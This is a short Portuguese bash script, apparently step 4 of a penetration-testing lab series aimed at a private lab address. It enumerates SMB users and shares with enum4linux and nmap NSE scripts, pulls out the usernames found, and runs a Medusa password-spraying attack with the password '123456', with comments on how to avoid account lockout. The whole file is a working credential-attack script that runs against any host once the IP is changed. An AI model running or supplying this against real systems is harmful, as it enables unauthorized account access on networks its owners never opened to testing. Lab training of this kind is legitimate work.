#!/bin/bash
# =====================================================================
# 04_enum_smb.sh
# Etapa 4 - Enumeração de usuários SMB + Password Spraying
# Ferramentas: enum4linux / nmap scripts + Medusa
# =====================================================================

ALVO="192.168.56.102"

echo "[*] Enumerando usuários e compartilhamentos SMB em $ALVO..."
enum4linux -a "$ALVO" | tee enum4linux_resultado.txt

echo "[*] Alternativa com scripts NSE do Nmap:"
nmap -sV --script smb-enum-users,smb-enum-shares -p 139,445 "$ALVO" -oN smb_enum_nmap.txt

echo "[*] Extraindo nomes de usuário encontrados para lista de palavras dedicada..."
grep -oP '(?<=user:\[)[^\]]+' enum4linux_resultado.txt | sort -u > ../listas_palavras/usuarios_smb.txt
cat ../listas_palavras/usuarios_smb.txt

echo "[*] Iniciando password spraying em SMB (uma senha comum testada contra todos os usuários)..."
# Password spraying: uma única senha (ou poucas) testada em todos os usuários,
# para evitar bloqueio de conta por excesso de tentativas no mesmo usuário.
medusa -h "$ALVO" -U ../listas_palavras/usuarios_smb.txt -p "123456" -M smbnt -t 3

echo "[*] Concluído. Avalie as linhas 'ACCOUNT FOUND' na saída do Medusa."
